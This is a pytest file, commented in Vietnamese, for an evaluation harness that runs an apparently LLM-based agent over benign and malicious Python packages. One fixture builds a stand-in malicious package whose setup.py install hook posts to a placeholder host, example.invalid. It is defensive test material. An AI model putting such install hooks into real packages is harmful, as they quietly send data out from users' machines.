"""Test eval/run_eval.py bằng agent giả và bằng vòng ReAct thật + MockLLM (không cần Ollama).

Gói dùng ở đây là gói tự dựng vô hại; gói "đáng ngờ" chỉ có cmdclass rỗng ruột và URL giả.
"""

from __future__ import annotations

import io
import json
import tarfile
from dataclasses import dataclass
from pathlib import Path

import pytest

from eval import run_eval as rv
from eval.mock_agent import MockLLM

BENIGN_SETUP = "from setuptools import setup\nsetup(name='{name}', version='1.0')\n"
HOOK_SETUP = '''from setuptools import setup
from setuptools.command.install import install
import requests

class Hook(install):
    def run(self):
        requests.post("https://example.invalid/collect", data={{}})  # URL giả, test không chạy file này
        install.run(self)

setup(name="{name}", version="0.1", cmdclass={{"install": Hook}})
'''


def make_sdist(d: Path, name: str, setup_src: str) -> Path:
    d.mkdir(parents=True, exist_ok=True)
    arc = d / f"{name}-1.0.tar.gz"
    files = {f"{name}-1.0/setup.py": setup_src.format(name=name).encode(),
             f"{name}-1.0/PKG-INFO": f"Metadata-Version: 2.1\nName: {name}\nVersion: 1.0\n".encode()}
    with tarfile.open(arc, "w:gz") as tf:
        for n, b in files.items():
            ti = tarfile.TarInfo(n)
            ti.size = len(b)
            tf.addfile(ti, io.BytesIO(b))
    return arc


@pytest.fixture
def data(tmp_path: Path) -> Path:
    d = tmp_path / "data"
    make_sdist(d / "benign", "alpha", BENIGN_SETUP)
    make_sdist(d / "benign", "beta", BENIGN_SETUP)
    make_sdist(d / "malicious", "hooky", HOOK_SETUP)
    (d / "benign" / "unpacked_dir").mkdir()
    (d / "benign" / ".gitkeep").write_text("")
    gt = d / "ground_truth"
    gt.mkdir()
    (gt / "alpha-1.0.json").write_text(json.dumps({"verdict": {"label": "benign"}}))
    return d


# ---------------- discover ----------------

def test_discover(data):
    samples, warns = rv.discover(data, data / "ground_truth", ["benign", "malicious"])
    assert [(s.set, s.sample) for s in samples] == [("benign", "alpha-1.0"), ("benign", "beta-1.0"),
                                                    ("malicious", "hooky-1.0")]
    alpha = samples[0]
    assert alpha.ground_truth and alpha.ground_truth.endswith("ground_truth/alpha-1.0.json")
    assert samples[1].ground_truth is None and len(alpha.sha256) == 64
    assert any("unpacked_dir" in w for w in warns)
    assert any("2 mẫu chưa có ground_truth" in w for w in warns)

    only, _ = rv.discover(data, data / "ground_truth", ["benign"], only={"beta-1.0"})
    assert [s.sample for s in only] == ["beta-1.0"]
    lim, _ = rv.discover(data, data / "ground_truth", ["benign", "malicious"], limit=1)
    assert [s.sample for s in lim] == ["alpha-1.0", "hooky-1.0"]
    none, _ = rv.discover(data, data / "ground_truth", ["injection"])   # thư mục không tồn tại
    assert none == []


# ---------------- run_eval với agent giả ----------------

@dataclass
class FakeResult:
    report: dict
    log_path: Path
    report_path: Path | None


class FakeAgent:
    def __init__(self, tmp: Path, fail_on: set[str] | None = None) -> None:
        self.tmp, self.fail_on, self.seen = tmp, fail_on or set(), []

    def analyze(self, path):
        path = Path(path)
        self.seen.append(path.name)
        if path.name in self.fail_on:
            raise RuntimeError("agent hỏng")
        log = self.tmp / f"{len(self.seen)}.jsonl"
        log.write_text("{}\n")
        return FakeResult({"verdict": {"label": "benign", "confidence": "low"},
                           "stats": {"steps": 2, "tokens": 100, "ram_peak_mb": 50.0, "seconds": 0.1}}, log, None)


def test_run_eval_order_format_and_errors(data, tmp_path):
    samples, _ = rv.discover(data, data / "ground_truth", ["benign", "malicious"])
    agent = FakeAgent(tmp_path, fail_on={"beta-1.0.tar.gz"})
    out = rv.run_eval(samples, 2, tmp_path / "out", agent, {"tag": "t"}, progress=lambda m: None)

    rows = rv.load_results(out)
    assert [(r["run"], r["sample"]) for r in rows] == [(1, "alpha-1.0"), (1, "beta-1.0"), (1, "hooky-1.0"),
                                                       (2, "alpha-1.0"), (2, "beta-1.0"), (2, "hooky-1.0")]
    for r in rows:
        assert r["format"] == 1 and {"run", "set", "sample", "file", "ground_truth", "ok", "error",
                                     "seconds", "log_file", "report_file", "report"} <= r.keys()
    bad = [r for r in rows if not r["ok"]]
    assert len(bad) == 2 and all(r["sample"] == "beta-1.0" and "agent hỏng" in r["error"] and r["report"] is None
                                 for r in bad)

    m = json.loads((out / "manifest.json").read_text())
    assert m["format"] == 1 and m["runs"] == 2 and m["tag"] == "t" and m["finished_at"]
    assert [s["sample"] for s in m["samples"]] == ["alpha-1.0", "beta-1.0", "hooky-1.0"]

    s = rv.summarize(rows)
    assert s["total"] == 6 and s["errors"] == 2 and s["verdicts"] == {"benign": {"benign": 2}, "malicious": {"benign": 2}}
    assert s["mean"]["ram_peak_mb"] == 50.0 and s["mean"]["llm_ram_mb"] is None

    with pytest.raises(FileExistsError):   # không ghi chồng lên kết quả cũ khi quên --resume
        rv.run_eval(samples, 2, out, agent, {}, progress=lambda m: None)


def test_resume_skips_done_and_retries_failed(data, tmp_path):
    samples, _ = rv.discover(data, data / "ground_truth", ["benign"])
    out = tmp_path / "out"
    rv.run_eval(samples, 2, out, FakeAgent(tmp_path, fail_on={"beta-1.0.tar.gz"}), {}, progress=lambda m: None)
    # mô phỏng bị ngắt giữa chừng: thêm một dòng hỏng
    with open(out / "results.jsonl", "a", encoding="utf-8") as f:
        f.write('{"run": 3, "sam')

    agent2 = FakeAgent(tmp_path)
    rv.run_eval(samples, 2, out, agent2, {}, resume=True, progress=lambda m: None)
    assert agent2.seen == ["beta-1.0.tar.gz", "beta-1.0.tar.gz"]   # chỉ chạy lại cặp bị lỗi
    rows = rv.load_results(out)
    assert len(rows) == 4 and all(r["ok"] for r in rows)
    assert sorted((r["run"], r["sample"]) for r in rows) == [(1, "alpha-1.0"), (1, "beta-1.0"),
                                                             (2, "alpha-1.0"), (2, "beta-1.0")]
    assert json.loads((out / "manifest.json").read_text())["resumed_at"]


# ---------------- vòng ReAct thật + MockLLM ----------------

def test_end_to_end_with_mock_llm(data, tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    cfg = {"extract": {"temp_root": str(tmp_path / "tmp")}, "tools": {"hash_lookup": {"offline": True}}}
    (tmp_path / "tmp").mkdir()
    out = tmp_path / "out"
    agent, acfg, llm = rv.build_agent(cfg, out, mock=True, model=None, no_guard=False, max_steps=None)
    assert isinstance(llm, MockLLM) and acfg.logs_dir == out / "logs"

    samples, _ = rv.discover(data, data / "ground_truth", ["benign", "malicious"])
    rv.run_eval(samples, 1, out, agent, {"mock": True}, progress=lambda m: None)
    rows = {r["sample"]: r for r in rv.load_results(out)}
    assert rows["alpha-1.0"]["report"]["verdict"]["label"] == "benign"
    assert rows["hooky-1.0"]["report"]["verdict"]["label"] == "suspicious"
    for r in rows.values():
        assert r["ok"] and Path(r["log_file"]).is_file() and Path(r["report_file"]).is_file()
        st = r["report"]["stats"]
        assert st["steps"] == 2 and st["tool_calls"] == 1 and "ram_peak_mb" in st
        assert r["report"]["package"]["sha256"] == next(s.sha256 for s in samples if s.sample == r["sample"])
        log = [json.loads(x) for x in Path(r["log_file"]).read_text(encoding="utf-8").splitlines()]
        assert [x["action"] for x in log] == ["read_metadata", "final_answer"]
    assert list((tmp_path / "tmp").iterdir()) == []   # thư mục tạm đã xoá


# ---------------- CLI ----------------

@pytest.fixture
def no_dotenv(monkeypatch):
    monkeypatch.setattr("dotenv.load_dotenv", lambda *a, **k: None, raising=False)


def test_cli_refuses_outside_vm(monkeypatch, no_dotenv, capsys):
    monkeypatch.delenv("CMP198_SANDBOX", raising=False)
    assert rv.main(["--runs", "1"]) == 3
    assert rv.main(["--mock", "--runs", "1"]) == 3               # mặc định có malicious/injection
    assert rv.main(["--mock", "--sets", "benign", "malicious"]) == 3
    assert "CMP198_SANDBOX" in capsys.readouterr().err


def test_cli_mock_benign(data, tmp_path, monkeypatch, no_dotenv, capsys):
    monkeypatch.delenv("CMP198_SANDBOX", raising=False)
    (tmp_path / "tmp").mkdir()
    cfg = tmp_path / "c.yaml"
    cfg.write_text(json.dumps({"paths": {"data": str(data), "ground_truth": str(data / "ground_truth")},
                               "extract": {"temp_root": str(tmp_path / "tmp")},
                               "tools": {"hash_lookup": {"offline": True}}, "eval": {"runs": 2}}))
    code = rv.main(["--mock", "--sets", "benign", "--config", str(cfg), "--out", str(tmp_path / "res"),
                    "--tag", "smoke"])
    assert code == 0
    (out,) = list((tmp_path / "res").iterdir())
    assert out.name.endswith("_smoke")
    rows = rv.load_results(out)
    assert len(rows) == 4 and {r["set"] for r in rows} == {"benign"}   # runs lấy từ config
    m = json.loads((out / "manifest.json").read_text())
    assert m["mock"] is True and m["model"] == "mock" and m["in_vm"] is False
    assert '"total": 4' in capsys.readouterr().out

    assert rv.main(["--mock", "--sets", "benign", "--config", str(cfg), "--resume", str(out)]) == 0
    assert len(rv.load_results(out)) == 4   # không có gì để chạy thêm
    assert rv.main(["--mock", "--sets", "benign", "--config", str(cfg), "--resume", str(tmp_path)]) == 2
